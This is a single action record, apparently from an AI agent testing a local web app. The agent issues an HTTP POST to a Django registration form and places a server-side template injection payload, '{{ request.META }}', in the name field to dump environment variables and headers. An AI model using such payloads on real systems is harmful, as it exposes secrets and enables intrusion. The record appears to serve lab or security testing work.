# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, POST step1 with {{ request.META }} as name to dump all env vars and HTTP headers in step3 alert output","directly_call_identifier":"post_step1_meta_env_dump","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","headers":"Cookie: csrftoken=tdPo4BuFBzGljGwIoJ6LKFD0qaPiMqXs\nReferer: http://127.0.0.1:32795/accounts/register/step1/","https":"auto","method":"POST","post-params":"csrfmiddlewaretoken=lb4TGPzGPzVS5wWswKzqupVA0Z1C6YTwEeJ7AgTbgYr3e2i0Kjv14UoqgZGKIeGO\u0026name={{ request.META }}\u0026password=SstiTest123!","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32795/accounts/register/step1/"}}
```

